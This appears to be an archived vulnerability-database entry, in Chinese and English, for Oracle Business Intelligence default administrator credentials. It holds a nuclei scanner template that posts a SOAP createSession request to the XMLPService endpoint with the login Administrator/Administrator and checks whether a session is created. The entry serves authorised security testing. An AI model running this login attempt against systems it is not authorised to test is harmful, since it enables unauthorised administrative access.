---
title: 'oracle-business-intelligence-login: Oracle Business Intelligence Default Login'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: Oracle Business Intelligence
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/oracle/businessintelligence-default-login.yaml
biupoc_url: https://poc.biu.life/ti/AnXqJ-D0D9-iooM0jUfLn-2I--VA0z30XQNFJI6Zx6UTiUwEIygGDZyAGrLpnDRspjr8w-OtTNfu6nmCcLETQBSjxijR54XbAax-kydeqCSnFFg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/oracle/businessintelligence-default-login.yaml
- https://www.acunetix.com/vulnerabilities/web/oracle-business-intelligence-default-administrative-credentials/
- https://docs.oracle.com/cd/E12096_01/books/AnyDeploy/AnyDeployMisc2.html
- https://forums.oracle.com/ords/apexds/post/default-administrator-password-in-bi-administration-tool-se-0255
- https://forums.oracle.com/ords/apexds/post/business-analytics-default-username-password-6494
- https://docs.oracle.com/en/middleware/bi/analytics-server/administer-publisher-oas/manage-bi-system-user-credentials.html
- https://dba.stackexchange.com/questions/143047/what-is-the-default-username-and-password-to-the-oracle-pre-built-virtual-machin
- https://docs.oracle.com/middleware/12212/bip/BIPUG/GUID-F56BFAC0-E9FF-44DE-BAE0-05E822E14F39.htm
- https://forums.oracle.com/ords/apexds/post/can-not-login-oracle-bi-publisher-enterprise-with-administr-0731
---

# oracle-business-intelligence-login: Oracle Business Intelligence Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AnXqJ-D0D9-iooM0jUfLn-2I--VA0z30XQNFJI6Zx6UTiUwEIygGDZyAGrLpnDRspjr8w-OtTNfu6nmCcLETQBSjxijR54XbAax-kydeqCSnFFg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Oracle Business Intelligence
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle Business Intelligence default admin credentials were discovered.

## PoC

```yaml
id: oracle-business-intelligence-login

info:
  name: Oracle Business Intelligence Default Login
  author: milo2012
  severity: high
  description: Oracle Business Intelligence default admin credentials were discovered.
  reference:
    - https://docs.oracle.com/cd/E12096_01/books/AnyDeploy/AnyDeployMisc2.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: oracle,default-login,vuln

http:
  - raw:
      - |
        POST /xmlpserver/services/XMLPService HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml
        SOAPAction: ""
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8

        <soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rep="http://xmlns.oracle.com/oxp/service/report">
           <soapenv:Header/>
           <soapenv:Body>
              <rep:createSession soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
                 <username xsi:type="xsd:string">{{username}}</username>
                 <password xsi:type="xsd:string">{{password}}</password>
                 <domain xsi:type="xsd:string">bi</domain>
              </rep:createSession>
           </soapenv:Body>
        </soapenv:Envelope>

    payloads:
      username:
        - Administrator
      password:
        - Administrator
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - 'createSessionReturn'
        part: body
# digest: 490a00463044022003a6eb223573ec3fc12fb2179f2a991f0395c497454b9807a155fb30d45e807302203cf58185e2322e108a97e403883500d91428ab34d006bd3200ecf212f4f8fc23:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-business-intelligence-login-oracle-business-intelligence-default-login.yaml`](../../pocs/2025/2025_oracle-business-intelligence-login-oracle-business-intelligence-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/oracle/businessintelligence-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/oracle/businessintelligence-default-login.yaml
- https://www.acunetix.com/vulnerabilities/web/oracle-business-intelligence-default-administrative-credentials/
- https://docs.oracle.com/cd/E12096_01/books/AnyDeploy/AnyDeployMisc2.html
- https://forums.oracle.com/ords/apexds/post/default-administrator-password-in-bi-administration-tool-se-0255
- https://forums.oracle.com/ords/apexds/post/business-analytics-default-username-password-6494
- https://docs.oracle.com/en/middleware/bi/analytics-server/administer-publisher-oas/manage-bi-system-user-credentials.html
- https://dba.stackexchange.com/questions/143047/what-is-the-default-username-and-password-to-the-oracle-pre-built-virtual-machin
- https://docs.oracle.com/middleware/12212/bip/BIPUG/GUID-F56BFAC0-E9FF-44DE-BAE0-05E822E14F39.htm
- https://forums.oracle.com/ords/apexds/post/can-not-login-oracle-bi-publisher-enterprise-with-administr-0731
